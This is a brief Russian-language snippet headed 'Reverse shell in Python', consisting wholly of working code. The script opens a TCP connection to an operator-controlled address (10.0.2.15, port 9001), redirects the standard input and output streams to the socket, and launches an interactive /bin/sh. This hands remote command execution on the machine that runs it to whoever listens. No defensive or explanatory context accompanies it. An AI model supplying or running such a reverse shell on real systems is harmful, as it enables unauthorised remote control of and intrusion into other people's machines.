Реверс шелл на Python:
```python
  import socket
  import subprocess
  import os
  
  def main():
      # Параметры
      MY_IP = "10.0.2.15"  # IP вашей машины
      PORT = 9001     # Порт для прослушивания
  
      # Создаём сокет и подключаемся
      s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      s.connect((MY_IP, PORT))
  
      # Перенаправляем стандартные потоки (stdin, stdout, stderr) на сокет
      os.dup2(s.fileno(), 0)
      os.dup2(s.fileno(), 1)
      os.dup2(s.fileno(), 2)
  
      # Запускаем оболочку /bin/sh
      subprocess.call(["/bin/sh", "-i"])
  
  if __name__ == "__main__":
      main()
```
